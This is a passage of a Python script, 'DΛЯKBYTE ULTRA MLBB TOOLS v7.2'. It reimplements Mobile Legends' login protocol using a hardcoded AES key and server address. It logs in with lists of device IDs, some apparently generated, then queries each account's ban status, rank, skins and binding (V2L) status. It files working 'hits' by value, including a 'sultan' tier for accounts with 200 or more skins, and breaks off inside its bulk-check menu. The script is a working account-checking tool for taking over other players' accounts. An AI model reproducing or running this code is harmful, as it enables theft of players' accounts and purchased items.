#!/usr/bin/env python3
# ===================================================================
# 『DΛЯKBYTE』 - ULTRA MLBB TOOLS v7.2 (FULL FIX)
# Created by: @Xoni_l
# Live check + Skin buckets + Ban fix + Real-time display
# ===================================================================

import os, sys, time, random, uuid, json, threading, socket, zlib
import struct, re, requests
from enum import Enum
from typing import Tuple, Dict, Any, List, Optional
from Crypto.Cipher import AES
from colorama import init, Fore, Style
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timezone, timedelta
import zstandard as zstd

init(autoreset=True)

# ────────────────────────────────────────────────────────────────
# CONFIG
# ────────────────────────────────────────────────────────────────
TZ_WIB = timezone(timedelta(hours=7))
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
OUTPUT_DIR = os.path.join(BASE_DIR, "PREMIUM_DEVID_SEKER_OUTPUT")

AES_KEY     = bytes.fromhex('2dd646797ec5a7ae563a37ce5e6d8576')
AES_IV      = b'\x00' * 16
SERVER_HOST = 'login.ml.youngjoygame.com'
SERVER_PORT = 30021

CLIENT_VERSION = '2.2.16.1232.1'
CHANNEL = 'and_usa'
LANGUAGE = 'en'
AVG_BYTES_PER_LINE = 80
HEX_CHARS = "0123456789abcdef"

FOLDERS = {
    "generated": "00_Generated", "login": "01_Login_Success",
    "detail": "03_Hasil_Detail_8Req", "rank_warrior": "04_Rank_Warrior",
    "rank_elite": "05_Rank_Elite", "rank_master": "06_Rank_Master",
    "rank_gm": "07_Rank_Grandmaster", "rank_epic": "08_Rank_Epic",
    "rank_legend": "09_Rank_Legend", "rank_mythic": "10_Rank_Mythic",
    "v2l_active": "11_V2L_Active", "v2l_inactive": "12_V2L_Inactive",
    "sultan": "13_Sultan", "error": "99_Error",
    "lookup": "20_Lookup_Results",
    "live": "21_Live_Results",
    "skin_buckets": "23_Skin_Buckets",
}

def ensure_dirs():
    os.makedirs(OUTPUT_DIR, exist_ok=True)
    for f in FOLDERS.values():
        os.makedirs(os.path.join(OUTPUT_DIR, f), exist_ok=True)
ensure_dirs()

FILES = {
    "generated": os.path.join(OUTPUT_DIR, FOLDERS["generated"], "generated_devices.txt"),
    "all_hits": os.path.join(OUTPUT_DIR, FOLDERS["detail"], "all_hits_detail.txt"),
    "raw": os.path.join(OUTPUT_DIR, FOLDERS["detail"], "raw_devices_detail.txt"),
    "banned": os.path.join(OUTPUT_DIR, FOLDERS["error"], "banned_accounts.txt"),
    "lookup": os.path.join(OUTPUT_DIR, FOLDERS["lookup"], "lookup_results.txt"),
    "live": os.path.join(OUTPUT_DIR, FOLDERS["live"], "live_check.jsonl"),
    "devices_valid": os.path.join(OUTPUT_DIR, FOLDERS["login"], "valid_devices.txt"),
    "skin_1_10": os.path.join(OUTPUT_DIR, FOLDERS["skin_buckets"], "skin_1_10.txt"),
    "skin_20_50": os.path.join(OUTPUT_DIR, FOLDERS["skin_buckets"], "skin_20_50.txt"),
    "skin_50_100": os.path.join(OUTPUT_DIR, FOLDERS["skin_buckets"], "skin_50_100.txt"),
    "skin_100_plus": os.path.join(OUTPUT_DIR, FOLDERS["skin_buckets"], "skin_100_plus.txt"),
}

# ────────────────────────────────────────────────────────────────
# LIVE DISPLAY ENGINE (Real-time + skin buckets + banned panel)
# ────────────────────────────────────────────────────────────────
class LiveDisplay:
    def __init__(self):
        self.lock = threading.Lock()
        self.stats = {
            'total': 0, 'processed': 0, 'hits': 0,
            'banned': 0, 'failed': 0, 'v2l_active': 0,
            'skin_1_10': 0, 'skin_20_50': 0,
            'skin_50_100': 0, 'skin_100_plus': 0,
            'highest_skin': 0, 'highest_skin_ign': '',
        }
        self.recent = []
        self.banned_recent = []
        self.start_time = time.time()
        self.running = True

    def update(self, result: Dict):
        with self.lock:
            self.stats['processed'] += 1

            # ── BAN CHECK FIRST ──────────────────────────
            if result.get('banned'):
                self.stats['banned'] += 1
                self.banned_recent.append(result)
                if len(self.banned_recent) > 5:
                    self.banned_recent.pop(0)
                return
            # ─────────────────────────────────────────────

            if result.get('success'):
                self.stats['hits'] += 1
                s = result.get('skins', 0) or 0

                if 1 <= s <= 10:
                    self.stats['skin_1_10'] += 1
                elif 20 <= s <= 50:
                    self.stats['skin_20_50'] += 1
                elif 50 < s <= 100:
                    self.stats['skin_50_100'] += 1
                elif s > 100:
                    self.stats['skin_100_plus'] += 1

                if result.get('v2l') == 'ACTIVE':
                    self.stats['v2l_active'] += 1
                if s > self.stats['highest_skin']:
                    self.stats['highest_skin'] = s
                    self.stats['highest_skin_ign'] = result.get('nickname', '?')

                self.recent.append(result)
                if len(self.recent) > 5:
                    self.recent.pop(0)
            else:
                self.stats['failed'] += 1

    def render(self):
        with self.lock:
            st = self.stats.copy()
            recent = list(self.recent)
            banned_recent = list(self.banned_recent)

        elapsed = time.time() - self.start_time
        speed = st['processed'] / elapsed if elapsed > 0 else 0
        pct = (st['processed'] * 100 // st['total']) if st['total'] > 0 else 0
        bar_len = 30
        filled = int(bar_len * pct / 100)
        bar = "█" * filled + "░" * (bar_len - filled)

        out = []
        out.append(f"\033[2J\033[H")
        out.append(f"{Fore.CYAN}  ╭──────────────────────────────────────────────────────────╮")
        out.append(f"  │  {Fore.MAGENTA}⚡ LIVE CHECK DASHBOARD{Fore.CYAN}  •  {Fore.YELLOW}v7.2{Fore.CYAN}                     │")
        out.append(f"  ╰──────────────────────────────────────────────────────────╯{Style.RESET_ALL}\n")
        out.append(f"  {Fore.CYAN}[{Fore.GREEN}{bar}{Fore.CYAN}] {Fore.WHITE}{pct}%{Style.RESET_ALL}")
        out.append(f"  {Fore.YELLOW}▸ Progress: {Fore.WHITE}{st['processed']}/{st['total']}{Style.RESET_ALL}")
        out.append(f"  {Fore.YELLOW}▸ Speed:    {Fore.WHITE}{speed:.2f}/s{Style.RESET_ALL}")
        out.append(f"  {Fore.YELLOW}▸ Elapsed:  {Fore.WHITE}{elapsed:.0f}s{Style.RESET_ALL}\n")

        out.append(f"  {Fore.CYAN}┌─ RESULTS ─────────────────────────────────────────┐{Style.RESET_ALL}")
        out.append(f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.GREEN}✅ Valid Hits{Style.RESET_ALL}     : {Fore.GREEN}{st['hits']}{Style.RESET_ALL}")
        out.append(f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.RED}🚫 Banned{Style.RESET_ALL}         : {Fore.RED}{st['banned']}{Style.RESET_ALL}")
        out.append(f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.RED}❌ Failed{Style.RESET_ALL}         : {Fore.RED}{st['failed']}{Style.RESET_ALL}")
        out.append(f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.GREEN}🔐 V2L Active{Style.RESET_ALL}     : {Fore.GREEN}{st['v2l_active']}{Style.RESET_ALL}")
        out.append(f"  {Fore.CYAN}└───────────────────────────────────────────────────┘{Style.RESET_ALL}\n")

        out.append(f"  {Fore.CYAN}┌─ SKIN CATEGORIES ────────────────────────────────┐{Style.RESET_ALL}")
        out.append(f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.YELLOW}1  - 10   Skins{Style.RESET_ALL}  : {Fore.YELLOW}{st['skin_1_10']:,}{Style.RESET_ALL} accounts")
        out.append(f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.YELLOW}20 - 50   Skins{Style.RESET_ALL}  : {Fore.YELLOW}{st['skin_20_50']:,}{Style.RESET_ALL} accounts")
        out.append(f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.YELLOW}50 - 100  Skins{Style.RESET_ALL}  : {Fore.YELLOW}{st['skin_50_100']:,}{Style.RESET_ALL} accounts")
        out.append(f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.MAGENTA}100+      Skins{Style.RESET_ALL}  : {Fore.MAGENTA}{st['skin_100_plus']:,}{Style.RESET_ALL} accounts")
        out.append(f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.MAGENTA}👑 Highest{Style.RESET_ALL}         : {Fore.MAGENTA}{st['highest_skin']}{Style.RESET_ALL} ({st['highest_skin_ign'][:15]})")
        out.append(f"  {Fore.CYAN}└───────────────────────────────────────────────────┘{Style.RESET_ALL}\n")

        out.append(f"  {Fore.CYAN}┌─ RECENT HITS ─────────────────────────────────────┐{Style.RESET_ALL}")
        if recent:
            for r in recent:
                v2l_icon = "🟢" if r.get('v2l') == "ACTIVE" else "🔴" if r.get('v2l') == "INACTIVE" else "⚪"
                line = f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.GREEN}✓{Style.RESET_ALL} {r.get('nickname','?')[:14]:<14} {r.get('rank','')[:18]:<18} {Fore.YELLOW}S:{r.get('skins',0)}{Style.RESET_ALL} {v2l_icon}"
                out.append(line)
        else:
            out.append(f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.LIGHTBLACK_EX}Waiting for hits...{Style.RESET_ALL}")
        out.append(f"  {Fore.CYAN}└───────────────────────────────────────────────────┘{Style.RESET_ALL}\n")

        out.append(f"  {Fore.CYAN}┌─ RECENT BANNED ───────────────────────────────────┐{Style.RESET_ALL}")
        if banned_recent:
            for r in banned_recent:
                line = f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.RED}✗{Style.RESET_ALL} {r.get('nickname','?')[:16]:<16} {Fore.RED}{str(r.get('ban_status','BANNED'))[:30]}{Style.RESET_ALL}"
                out.append(line)
        else:
            out.append(f"  {Fore.CYAN}│{Style.RESET_ALL} {Fore.LIGHTBLACK_EX}No bans detected{Style.RESET_ALL}")
        out.append(f"  {Fore.CYAN}└───────────────────────────────────────────────────┘{Style.RESET_ALL}\n")
        out.append(f"  {Fore.LIGHTBLACK_EX}Press Ctrl+C to stop{Style.RESET_ALL}")

        print("\n".join(out), flush=True)

# ────────────────────────────────────────────────────────────────
# RANK
# ────────────────────────────────────────────────────────────────
def map_rank(p) -> str:
    if not p or not isinstance(p, (int, float)) or p <= 0: return "Unranked"
    p = int(p)
    if p >= 136:
        s = p - 136
        if s >= 100: return f"Mythical Immortal ({s}★)"
        if s >= 50: return f"Mythical Glory ({s}★)"
        if s >= 25: return f"Mythical Honor ({s}★)"
        return f"Mythic ({s}★)"
    ranks = [(105,"Legend",5,["V","IV","III","II","I"]),
             (75,"Epic",5,["V","IV","III","II","I"]),
             (45,"Grandmaster",5,["V","IV","III","II","I"]),
             (25,"Master",4,["IV","III","II","I"]),
             (10,"Elite",3,["IV","III","II","I"]),
             (1,"Warrior",3,["III","II","I"])]
    for th, name, ds, dn in ranks:
        if p >= th:
            off = p - th
            di = min(len(dn)-1, off // ds)
            st = (off % ds) + 1
            return f"{name} {dn[di]} ({st}★)"
    return "Warrior III (1★)"

def get_rank_cat(r: str) -> str:
    rl = r.lower()
    if "warrior" in rl: return "warrior"
    if "elite" in rl: return "elite"
    if "grandmaster" in rl: return "gm"
    if "master" in rl and "grand" not in rl: return "master"
    if "epic" in rl: return "epic"
    if "legend" in rl: return "legend"
    if "mythic" in rl or "immortal" in rl or "glory" in rl or "honor" in rl: return "mythic"
    return "other"

# ────────────────────────────────────────────────────────────────
# SDP PROTOCOL
# ────────────────────────────────────────────────────────────────
class SdpDataType(Enum):
    INTEGER_POSITIVE=0; INTEGER_NEGATIVE=1; FLOAT=2; DOUBLE=3
    STRING=4; LIST=5; DICT=6; STRUCT_BEGIN=7; STRUCT_END=8

class SdpStruct(dict):
    def __init__(self, data=None):
        super().__init__()
        self.data = b''; self.offset = 0
        if isinstance(data, bytes):
            self.data = data; self._unpack()
        elif data is not None:
            self.update(data); self._pack()

    def _pack(self):
        self.data = bytes([SdpDataType.STRUCT_BEGIN.value << 4])
        for k, v in sorted(self.items()): self._pack_item(k, v)
        self.data += bytes([SdpDataType.STRUCT_END.value << 4])

    def _unpack(self):
        if not self.data: return
        if self.data[0] >> 4 == SdpDataType.STRUCT_BEGIN.value: self.offset = 1
        while self.offset < len(self.data):
            k, v = self._unpack_item()
            if isinstance(v, SdpDataType) and v == SdpDataType.STRUCT_END: break
            self[k] = v

    def _write_varint(self, n):
        r = bytearray()
        while n >= 0x80: r.append((n & 0x7F) | 0x80); n >>= 7
        r.append(n & 0x7F); return bytes(r)

    def _read_varint(self):
        n = 1; val = self.data[self.offset] & 0x7F
        while self.data[self.offset + n - 1] >= 0x80:
            val |= (self.data[self.offset + n] & 0x7F) << (7 * n); n += 1
        self.offset += n; return val

    def _pack_header(self, t, d):
        if t < 15: self.data += bytes([(d.value << 4) | t])
        else: self.data += bytes([(d.value << 4) | 15]) + self._write_varint(t)

    def _pack_item(self, t, v):
        if isinstance(v, bool):
            self._pack_header(t, SdpDataType.INTEGER_POSITIVE)
            self.data += self._write_varint(1 if v else 0)
        elif isinstance(v, int):
            if v < 0: self._pack_header(t, SdpDataType.INTEGER_NEGATIVE); self.data += self._write_varint(-v)
            else: self._pack_header(t, SdpDataType.INTEGER_POSITIVE); self.data += self._write_varint(v)
        elif isinstance(v, float):
            self._pack_header(t, SdpDataType.DOUBLE)
            self.data += self._write_varint(8) + struct.pack("<d", v)
        elif isinstance(v, (str, bytes)):
            self._pack_header(t, SdpDataType.STRING)
            e = v.encode('utf-8') if isinstance(v, str) else v
            self.data += self._write_varint(len(e)) + e
        elif isinstance(v, list):
            self._pack_header(t, SdpDataType.LIST)
            self.data += self._write_varint(len(v))
            for i in v: self._pack_item(0, i)
        elif isinstance(v, dict):
            if isinstance(v, SdpStruct):
                self._pack_header(t, SdpDataType.STRUCT_BEGIN)
                for k, x in sorted(v.items()): self._pack_item(k, x)
                self.data += bytes([SdpDataType.STRUCT_END.value << 4])
            else:
                self._pack_header(t, SdpDataType.DICT)
                self.data += self._write_varint(len(v))
                for k, x in sorted(v.items()):
                    self._pack_item(0, k); self._pack_item(0, x)

    def _unpack_item(self):
        if self.offset >= len(self.data): return 0, None
        h = self.data[self.offset]; t = h & 0xF; d = SdpDataType(h >> 4)
        self.offset += 1
        if t == 15: t = self._read_varint()
        if d == SdpDataType.INTEGER_POSITIVE: return t, self._read_varint()
        if d == SdpDataType.INTEGER_NEGATIVE: return t, -self._read_varint()
        if d == SdpDataType.DOUBLE: return t, struct.unpack("<d", self._read_varint().to_bytes(8,'little'))[0]
        if d == SdpDataType.STRING:
            l = self._read_varint(); r = self.data[self.offset:self.offset+l]; self.offset += l
            try: return t, r.decode('utf-8')
            except: return t, r
        if d == SdpDataType.LIST:
            l = self._read_varint(); return t, [self._unpack_item()[1] for _ in range(l)]
        if d == SdpDataType.DICT:
            l = self._read_varint(); res = {}
            for _ in range(l):
                _, k = self._unpack_item(); _, v = self._unpack_item(); res[k] = v
            return t, res
        if d == SdpDataType.STRUCT_BEGIN:
            res = {}
            while True:
                k, v = self._unpack_item()
                if isinstance(v, SdpDataType) and v == SdpDataType.STRUCT_END: break
                res[k] = v
            return t, SdpStruct(res)
        if d == SdpDataType.STRUCT_END: return t, SdpDataType.STRUCT_END
        return t, None

# ────────────────────────────────────────────────────────────────
# CONNECTION
# ────────────────────────────────────────────────────────────────
class BaseConn:
    def __init__(self, host, port):
        self.host = host; self.port = port; self.seq = 1
        self.sock = None; self.q = b''
    def connect(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.connect((self.host, self.port)); self.sock.settimeout(5)
    def cleanup(self):
        if self.sock:
            try: self.sock.close()
            except: pass
            self.seq = 1; self.sock = None
    def __enter__(self): self.connect(); return self
    def __exit__(self, *a): self.cleanup()
    def send_data(self, pid, sdp):
        pkt = SdpStruct({0:pid, 1:self.seq, 5:sdp.data}).data
        comp = zstd.compress(pkt)
        flags = (len(comp)+4) | (16<<24)
        self.sock.send(flags.to_bytes(4,'big') + comp); self.seq += 1
    def recv_data(self):
        try:
            while len(self.q) < 4:
                d = self.sock.recv(4096)
                if not d: return None, None
                self.q += d
            flags = int.from_bytes(self.q[:4],'big')
            sz = flags & 0xFFFFFF; ct = flags >> 24
            while len(self.q) < sz:
                d = self.sock.recv(4096)
                if not d: return None, None
                self.q += d
            data = self.q[4:sz]; self.q = self.q[sz:]
            if ct == 1: data = zlib.decompress(data)
            elif ct == 16: data = zstd.decompress(data)
            elif ct in (2,3,18):
                c = AES.new(AES_KEY, AES.MODE_CBC, iv=AES_IV)
                data = c.decrypt(data[:-1] if len(data)%16 else data).rstrip(b'\x00')
                if ct == 3: data = zlib.decompress(data)
                elif ct == 18: data = zstd.decompress(data)
            r = SdpStruct(data); pid = r.get(0)
            if pid is None: return None, None
            body = r.get(6) or r.get(5)
            return (pid, SdpStruct(body)) if body and isinstance(body, bytes) else (pid, None)
        except socket.timeout: return -1, None
        except: return None, None

class GameLogin(BaseConn):
    def __init__(self, dev):
        super().__init__(SERVER_HOST, SERVER_PORT)
        self.dev = dev
        raw = dev.strip()
        if raw.startswith(("and_","ios_")): raw = raw[4:]
        self.imei = raw[:32] if len(raw)>=32 else raw
        self.android = raw[32:48] if len(raw)>=48 else ""
        self.adid = raw[48:] if len(raw)>48 else ""
    def run(self):
        try:
            self.connect()
            self.send_data(1, SdpStruct({0:self.dev,1:f'gps_adid={self.adid}&android_id={self.android}&device_unique_id={self.imei}',2:CLIENT_VERSION,3:CHANNEL,4:LANGUAGE}))
            pid, res = self.recv_data()
            if pid == 2 and res: return res.get(0), (res[2][0] if 2 in res else None), "NORMAL"
            return None, None, f"FAIL({pid})"
        except Exception as e: return None, None, f"ERR({e})"
        finally: self.cleanup()

class GameConn(BaseConn):
    def __init__(self, dev):
        super().__init__(SERVER_HOST, SERVER_PORT)
        self.dev = dev; raw = dev.strip()
        if raw.startswith(("and_","ios_")): raw = raw[4:]
        self.imei = raw[:32] if len(raw)>=32 else raw
        self.android = raw[32:48] if len(raw)>=48 else ""
        self.adid = raw[48:] if len(raw)>48 else ""
        self.acc=0; self.skey=''; self.zone=0; self.ghost=''; self.gport=0; self.cts=0; self.ban="NORMAL"
    def login_srv(self):
        if not self.sock or self.host != SERVER_HOST:
            self.cleanup(); self.host, self.port = SERVER_HOST, SERVER_PORT; self.connect()
        self.send_data(1, SdpStruct({0:self.dev,1:f'gps_adid={self.adid}&android_id={self.android}&device_unique_id={self.imei}',2:CLIENT_VERSION,3:CHANNEL,4:'en'}))
        pid, res = self.recv_data()
        if pid == 2 and res:
            self.acc = res.get(0); self.skey = res[1]; self.zone = res[2][0]; self.cts = res.get(19,0); self.ban = "NORMAL"
            return True
        self.ban = "LOGIN FAILED"
        return False
    def get_gs(self):
        self.send_data(5, SdpStruct({0:self.acc,1:self.skey,2:CLIENT_VERSION,5:self.zone,6:CHANNEL}))
        pid, res = self.recv_data()
        if pid == 6 and res:
            h, p = res[1].split(':'); self.ghost = h; self.gport = int(p); return True
        return False
    def conn_gs(self):
        self.cleanup(); self.host, self.port = self.ghost, self.gport; self.connect()
        self.send_data(10001, SdpStruct({0:self.acc,1:self.skey,2:self.zone,4:CLIENT_VERSION,13:CHANNEL,15:self.dev}))
        for _ in range(5):
            pid, res = self.recv_data()
            if pid == 10002: return True
            if pid in (-1,None): break
        return False
    def check_ban(self):
        self.send_data(10101, SdpStruct({0:0,2:2}))
        for _ in range(3):
            pid, res = self.recv_data()
            if pid == 20001 and res and isinstance(res, dict) and 0 in res and isinstance(res[0], dict):
                b = res[0]
                self.ban = f"BANNED (Reason: {b.get('ban_reason','Unknown')} | {b.get('endtime_day','0')}d {b.get('endtime_hour','0')}h)"
                return self.ban
            if pid in (-1,None,20002): break
        return self.ban
    def lookup(self, s):
        self.send_data(11153, SdpStruct({1:int(s)}))
        c = 0
        for _ in range(8):
            pid, res = self.recv_data()
            if pid in (-1,None): return None
            if pid == 11154: return res
            if pid == 20001:
                c += 1
                if c >= 2: return None
        return None
    def role_info(self, r, z):
        self.send_data(10128, SdpStruct({1:int(r),2:int(z)}))
        for _ in range(4):
            pid, res = self.recv_data()
            if pid in (-1,None): break
            if pid == 10129: return res
        return None
    def skin_info(self, r, z):
        self.send_data(10143, SdpStruct({0:int(r),1:int(z)}))
        for _ in range(4):
            pid, res = self.recv_data()
            if pid in (-1,None): break
            if pid == 10144: return res
        return None

def get_v2l(conn, r, z):
    try:
        conn.send_data(10208, SdpStruct({0:int(r),1:int(z)}))
        for _ in range(3):
            pid, res = conn.recv_data()
            if pid in (-1,None): break
            if pid == 10208 and res:
                d = dict(res)
                for t in [10,11,13,14,15,0,2,3,5,20,21]:
                    v = d.get(t)
                    if v is not None:
                        if isinstance(v,(int,float)): return "Enabled" if int(v)>0 else "Disabled"
    except: pass
    try:
        conn.send_data(10145, SdpStruct({0:int(r),1:int(z)}))
        for _ in range(3):
            pid, res = conn.recv_data()
            if pid in (-1,None): break
            if pid in (10146,10160) and res:
                d = dict(res)
                for t in [10,11,13,14,15,0,2,3,5]:
                    v = d.get(t)
                    if v is not None:
                        if isinstance(v,(int,float)): return "Enabled" if int(v)>0 else "Disabled"
    except: pass
    return "N/A"

# ────────────────────────────────────────────────────────────────
# SAVE ENGINE
# ────────────────────────────────────────────────────────────────
SAVE_LOCK = threading.Lock()
LIVE_JSON_LOCK = threading.Lock()

def rank_file(cat):
    rf = {
        "warrior": os.path.join(OUTPUT_DIR, FOLDERS["rank_warrior"], "warrior_hits.txt"),
        "elite": os.path.join(OUTPUT_DIR, FOLDERS["rank_elite"], "elite_hits.txt"),
        "master": os.path.join(OUTPUT_DIR, FOLDERS["rank_master"], "master_hits.txt"),
        "gm": os.path.join(OUTPUT_DIR, FOLDERS["rank_gm"], "grandmaster_hits.txt"),
        "epic": os.path.join(OUTPUT_DIR, FOLDERS["rank_epic"], "epic_hits.txt"),
        "legend": os.path.join(OUTPUT_DIR, FOLDERS["rank_legend"], "legend_hits.txt"),
        "mythic": os.path.join(OUTPUT_DIR, FOLDERS["rank_mythic"], "mythic_hits.txt"),
    }
    return rf.get(cat)

def is_saved(dev, fp):
    if not os.path.exists(fp): return False
    try:
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            return dev in f.read()
    except: return False

def format_card(dev, acc, zone, pd):
    return "\n".join([
        "═"*60,
        f"Device ID    : {dev}",
        f"Account      : {acc} ({zone})",
        f"Nickname     : {pd.get('nickname','N/A')} (Lv.{pd.get('level','N/A')})",
        f"Status       : {pd.get('ban_status','NORMAL')}",
        f"Rank         : {pd.get('current_rank','Unranked')}",
        f"Max Rank     : {pd.get('highest_rank','N/A')}",
        f"Heroes       : {pd.get('hero_count',0)}",
        f"Skins        : {pd.get('skin_count',0)}",
        f"V2L Status   : {pd.get('v2l_status','N/A')}",
        f"Created      : {pd.get('created_at','N/A')}",
        "═"*60,
    ])

def save_account(dev, acc, zone, pd):
    ban = pd.get('ban_status','NORMAL')
    if 'ban' in str(ban).lower():
        with SAVE_LOCK:
            with open(FILES["banned"], 'a', encoding='utf-8') as f:
                f.write(f"{dev} | {acc}:{zone} | {ban}\n")
        return

    nick = pd.get('nickname','N/A')
    if str(nick).lower() in ("unknown","guest",""): return

    v2l = pd.get('v2l_status','N/A')
    v2l_t = "ACTIVE" if str(v2l).lower() in ('enabled','yes','1','true') else \
            "INACTIVE" if str(v2l).lower() in ('disabled','no','0','false') else "N/A"
    cur = pd.get('current_rank','Unranked')
    cat = get_rank_cat(cur)
    card = format_card(dev, acc, zone, pd)
    skin_cnt = pd.get('skin_count', 0) or 0

    with SAVE_LOCK:
        if not is_saved(dev, FILES["all_hits"]):
            with open(FILES["all_hits"], 'a', encoding='utf-8') as f: f.write(card + "\n")
        if not is_saved(dev, FILES["raw"]):
            with open(FILES["raw"], 'a', encoding='utf-8') as f: f.write(dev + "\n")
        if not is_saved(dev, FILES["devices_valid"]):
            with open(FILES["devices_valid"], 'a', encoding='utf-8') as f: f.write(dev + "\n")

        rf = rank_file(cat)
        if rf and not is_saved(dev, rf):
            with open(rf, 'a', encoding='utf-8') as f: f.write(card + "\n")

        if v2l_t == "ACTIVE":
            vf = os.path.join(OUTPUT_DIR, FOLDERS["v2l_active"], "v2l_active.txt")
            if not is_saved(dev, vf):
                with open(vf, 'a', encoding='utf-8') as f: f.write(card + "\n")
        elif v2l_t == "INACTIVE":
            vf = os.path.join(OUTPUT_DIR, FOLDERS["v2l_inactive"], "v2l_inactive.txt")
            if not is_saved(dev, vf):
                with open(vf, 'a', encoding='utf-8') as f: f.write(card + "\n")

        # ── Skin bucket files ─────────────────────────
        s = skin_cnt
        if 1 <= s <= 10:
            sf = FILES["skin_1_10"]
        elif 20 <= s <= 50:
            sf = FILES["skin_20_50"]
        elif 50 < s <= 100:
            sf = FILES["skin_50_100"]
        elif s > 100:
            sf = FILES["skin_100_plus"]
        else:
            sf = None
        if sf and not is_saved(dev, sf):
            with open(sf, 'a', encoding='utf-8') as f: f.write(card + "\n")

        if skin_cnt >= 200:
            sultan_f = os.path.join(OUTPUT_DIR, FOLDERS["sultan"], "sultan.txt")
            if not is_saved(dev, sultan_f):
                with open(sultan_f, 'a', encoding='utf-8') as f: f.write(card + "\n")

# ────────────────────────────────────────────────────────────────
# LIVE CHECK FUNCTION (ban first, then data)
# ────────────────────────────────────────────────────────────────
def _append_live(res):
    try:
        with LIVE_JSON_LOCK:
            with open(FILES["live"], 'a', encoding='utf-8') as f:
                f.write(json.dumps(res, default=str) + "\n")
    except: pass

def check_device_live(dev):
    res = {
        'device_id': dev, 'success': False, 'banned': False,
        'account_id': None, 'zone_id': None, 'nickname': None,
        'level': 0, 'skins': 0, 'heroes': 0, 'rank': None,
        'highest_rank': None, 'v2l': 'N/A', 'created_at': None,
        'ban_status': 'NORMAL', 'error': None,
        'timestamp': datetime.now(TZ_WIB).isoformat(),
    }
    try:
        acc, zone, stat = GameLogin(dev).run()
        if not acc or not zone:
            res['error'] = stat
            if 'ban' in str(stat).lower():
                res['banned'] = True
                res['ban_status'] = stat
                with SAVE_LOCK:
                    with open(FILES["banned"], 'a', encoding='utf-8') as f:
                        f.write(f"{dev} | login | {stat}\n")
            _append_live(res)
            return res
        res['account_id'] = acc
        res['zone_id'] = zone

        with GameConn(dev) as conn:
            if not conn.login_srv():
                res['error'] = 'login fail'
                res['banned'] = True
                res['ban_status'] = conn.ban
                save_account(dev, acc, zone, {'ban_status': conn.ban, 'nickname': 'BANNED'})
                _append_live(res)
                return res
            if not conn.get_gs():
                res['error'] = 'gs fail'
                _append_live(res)
                return res
            if not conn.conn_gs():
                res['error'] = 'connect fail'
                _append_live(res)
                return res

            # ── BAN CHECK FIRST (critical) ───────────────
            ban = conn.check_ban()
            if 'ban' in str(ban).lower():
                res['banned'] = True
                res['ban_status'] = ban
                res['nickname'] = 'BANNED'
                res['success'] = True
                save_account(dev, acc, zone, {'ban_status': ban, 'nickname': 'BANNED'})
                _append_live(res)
                return res
            # ─────────────────────────────────────────────

            skin = conn.skin_info(acc, zone)
            v2l = get_v2l(conn, acc, zone)
            look = conn.lookup(acc)
            role = conn.role_info(acc, zone)

            pd = {}
            if look and isinstance(look, dict):
                if isinstance(look.get(0), list) and look[0] and isinstance(look[0][0], dict): pd = look[0][0]
                elif isinstance(look.get(0), dict): pd = look[0]
                else: pd = look

            skin = skin if isinstance(skin, dict) else {}
            role = role if isinstance(role, dict) else {}

            nick = pd.get(2) or skin.get(2) or role.get(2) or f"Player_{acc}"
            level = pd.get(3) or skin.get(3) or role.get(3) or 1
            skins = skin.get(10) if skin.get(10) is not None else pd.get(83, 0)
            heroes = skin.get(9) if skin.get(9) is not None else role.get(9, 0)
            cr = pd.get(8) or skin.get(6, 0) or role.get(8, 0) or 0
            mr = pd.get(95) or skin.get(15, 0) or role.get(9, 0) or 0

            ct = pd.get(42) or conn.cts
            created = ""
            if ct and isinstance(ct, (int, float)) and ct > 0:
                try:
                    dt = datetime.fromtimestamp(ct, tz=timezone.utc).astimezone(TZ_WIB)
                    created = dt.strftime("%Y-%m-%d %H:%M:%S WIB")
                except: pass

            res.update({
                'nickname': nick, 'level': level, 'skins': skins, 'heroes': heroes,
                'rank': map_rank(cr),
                'highest_rank': map_rank(mr) if mr else map_rank(cr),
                'v2l': "ACTIVE" if str(v2l).lower() in ('enabled','yes','1','true') else
                       "INACTIVE" if str(v2l).lower() in ('disabled','no','0','false') else "N/A",
                'ban_status': ban, 'created_at': created, 'success': True
            })
            save_account(dev, acc, zone, {
                'nickname': nick, 'level': level, 'skin_count': skins, 'hero_count': heroes,
                'current_rank': res['rank'], 'highest_rank': res['highest_rank'],
                'ban_status': ban, 'v2l_status': v2l, 'created_at': created
            })
    except Exception as e:
        res['error'] = str(e)
    _append_live(res)
    return res

# ────────────────────────────────────────────────────────────────
# UI
# ────────────────────────────────────────────────────────────────
def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def print_banner():
    clear_screen()
    print(f"""{Fore.CYAN}
  ╭──────────────────────────────────────────────────────────╮
  │  {Fore.MAGENTA}⚡ 『DΛЯKBYTE』{Fore.CYAN}  •  {Fore.YELLOW}v7.2{Fore.CYAN}                     │
  │  {Fore.WHITE}MLBB Live Check + Skin Buckets + Ban Fix{Fore.CYAN}            │
  │  {Fore.LIGHTBLACK_EX}Created by: {Fore.GREEN}@Xoni_l{Fore.CYAN}                                  │
  ╰──────────────────────────────────────────────────────────╯{Style.RESET_ALL}
""")

def print_header(title=""):
    print_banner()
    if title:
        print(f"  {Fore.YELLOW}▸ {Fore.WHITE}{title}{Style.RESET_ALL}\n")

def section(title):
    print(f"\n{Fore.CYAN}┌─ {Fore.YELLOW}{title} {Fore.CYAN}{'─' * (50 - len(title))}┐{Style.RESET_ALL}")

def end_section():
    print(f"{Fore.CYAN}└{'─' * 54}┘{Style.RESET_ALL}\n")

# ────────────────────────────────────────────────────────────────
# BULK LIVE CHECK
# ────────────────────────────────────────────────────────────────
def run_bulk_live():
    print_header("📦 LIVE BULK CHECK")

    section("Select Input File")
    import glob
    txt_files = glob.glob(os.path.join(OUTPUT_DIR, "**", "*.txt"), recursive=True)
